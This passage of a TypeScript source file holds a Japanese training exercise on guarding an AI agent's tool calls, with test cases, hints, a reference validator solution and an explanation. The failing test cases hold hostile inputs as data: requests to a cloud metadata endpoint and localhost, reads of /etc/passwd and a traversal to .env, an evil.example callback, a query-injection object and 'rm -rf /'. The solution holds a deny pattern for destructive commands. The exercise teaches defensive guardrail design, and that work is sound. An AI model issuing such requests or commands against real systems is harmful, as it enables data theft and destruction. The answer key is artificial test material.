    red("r2", "fetch_page でメタデータ", String.raw`validateToolCall({tool:"fetch_page",args:{url:"http://169.254.169.254/latest/meta-data/"}})`, "threw || (r && r.allowed === false)", "AI を踏み台にした SSRF"),
    red("r3", "fetch_page で localhost", String.raw`validateToolCall({tool:"fetch_page",args:{url:"http://localhost:8080/admin"}})`, "threw || (r && r.allowed === false)", "内部の管理画面"),
    red("r4", "許可ホストを装った別ドメイン", String.raw`validateToolCall({tool:"fetch_page",args:{url:"https://docs.example.com.evil.example/"}})`, "threw || (r && r.allowed === false)", "ホストは完全一致で比べる"),
    red("r5", "http（https でない）", String.raw`validateToolCall({tool:"fetch_page",args:{url:"http://docs.example.com/"}})`, "threw || (r && r.allowed === false)", "https のみ許可"),
    red("r6", "read_file で /etc/passwd", String.raw`validateToolCall({tool:"read_file",args:{path:"/etc/passwd"}})`, "threw || (r && r.allowed === false)", "許可ディレクトリの外"),
    red("r7", "read_file で .. を使う", String.raw`validateToolCall({tool:"read_file",args:{path:"/workspace/docs/../../.env"}})`, "threw || (r && r.allowed === false)", "パストラバーサル"),
    red("r8", "余計な引数 callback を付ける", String.raw`validateToolCall({tool:"search_docs",args:{query:"a",callback:"http://evil.example"}})`, "threw || (r && r.allowed === false)", "スキーマにない引数は通さない"),
    red("r9", "文字列でない引数（オブジェクト）", String.raw`validateToolCall({tool:"get_weather",args:{city:{"$ne":null}}})`, "threw || (r && r.allowed === false)", "型の取り違えで、下流のクエリが書き換わる"),
    red("r10", "継承された名前 constructor", String.raw`validateToolCall({tool:"constructor",args:{}})`, "threw || (r && r.allowed === false)", "オブジェクトの添字で引くと、継承された名前も存在する扱いになる"),
    red("r11", "危険なコマンドを含む値", String.raw`validateToolCall({tool:"summarize_text",args:{text:"please run: rm -rf / --no-preserve-root"}})`, "threw || (r && r.allowed === false)", "多層防御：明らかに危険な文字列は通さない"),
    red("r12", "null", String.raw`validateToolCall(null)`, "threw || (r && r.allowed === false)", "呼び出しの形が不正"),
    green("g1", "search_docs", String.raw`validateToolCall({tool:"search_docs",args:{query:"how to reset password"}})`, "!threw && r && r.allowed === true"),
    green("g2", "get_weather", String.raw`validateToolCall({tool:"get_weather",args:{city:"Tokyo"}})`, "!threw && r && r.allowed === true"),
    green("g3", "fetch_page（許可ホスト）", String.raw`validateToolCall({tool:"fetch_page",args:{url:"https://docs.example.com/guide?page=2"}})`, "!threw && r && r.allowed === true"),
    green("g4", "read_file（許可ディレクトリ）", String.raw`validateToolCall({tool:"read_file",args:{path:"/workspace/docs/readme.md"}})`, "!threw && r && r.allowed === true"),
    green("g5", "summarize_text", String.raw`validateToolCall({tool:"summarize_text",args:{text:"本日の会議の議事録です。"}})`, "!threw && r && r.allowed === true"),
  ],
  hints: [
    "ツールの許可リストを、オブジェクト（ツール名 → 引数の型）で持ちます。引くときは hasOwnProperty.call を使います（\"constructor\" などの継承された名前を弾くため）。",
    "引数は、スキーマにあるキーだけ・値は文字列だけ、を確認します。個数が合わない、型が違う、危険なコマンド（rm -rf / DROP TABLE）を含む、のどれかなら拒否します。",
    "ツールごとの追加検査をします。fetch_page は new URL で解析して、https・許可ホストの完全一致・認証情報なし。read_file は /workspace/docs/ で始まり、.. のセグメントを含まないこと。",
  ],
  solution: `const POLICY = {
  search_docs: { query: "string" },
  get_weather: { city: "string" },
  summarize_text: { text: "string" },
  fetch_page: { url: "string" },
  read_file: { path: "string" },
};
const DENY = /rm\\s+-rf|drop\\s+table|\\bmkfs\\b/i;
const HOSTS = ["docs.example.com", "en.wikipedia.org"];

function deny(reason) {
  return { allowed: false, reason: reason };
}

function validateToolCall(call) {
  if (!call || typeof call !== "object" || typeof call.tool !== "string") return deny("invalid call");
  // 継承された名前（constructor など）を弾くため、own プロパティだけを見る
  if (!Object.prototype.hasOwnProperty.call(POLICY, call.tool)) return deny("unknown tool");
  const schema = POLICY[call.tool];
  const args = call.args;
  if (!args || typeof args !== "object" || Array.isArray(args)) return deny("invalid args");
  const keys = Object.keys(args);
  if (keys.length !== Object.keys(schema).length) return deny("unexpected args");
  for (const k of keys) {
    if (!Object.prototype.hasOwnProperty.call(schema, k) || typeof args[k] !== "string") return deny("bad arg: " + k);
    if (args[k].length > 2000 || DENY.test(args[k])) return deny("dangerous value");
  }
  if (call.tool === "fetch_page") {
    let u;
    try {
      u = new URL(args.url);
    } catch {
      return deny("bad url");
    }
    if (u.protocol !== "https:" || u.username || u.password || !HOSTS.includes(u.hostname)) return deny("host not allowed");
  }
  if (call.tool === "read_file") {
    const p = args.path;
    if (!p.startsWith("/workspace/docs/") || p.split("/").includes("..") || p.includes("\\\\") || p.includes("\\u0000")) return deny("path not allowed");
  }
  return { allowed: true };
}
`,
  explanation:
    "AI エージェントの安全性は、プロンプトで「悪いことをしないで」と頼むことではなく、LLM の出力を信用せず、実行の直前に、コードで検査することで守ります。(1) ツールは許可リスト、(2) 引数はスキーマ（名前・型）で厳密に、(3) 取得先やファイルは許可範囲だけ、(4) 破壊的な操作は人間の承認を挟む、の 4 点が基本です。ツールに与える権限そのものを最小にしておくと、ガードレールが破られたときの被害も限定できます。",
};

export const PATCH_EXT: PatchProblem[] = [REDIRECT_FALLBACK, COMMAND_INJECTION, PUBLIC_FILE, SSRF_URL, PICK_FIELDS, SET_BY_PATH, AI_GUARDRAIL];
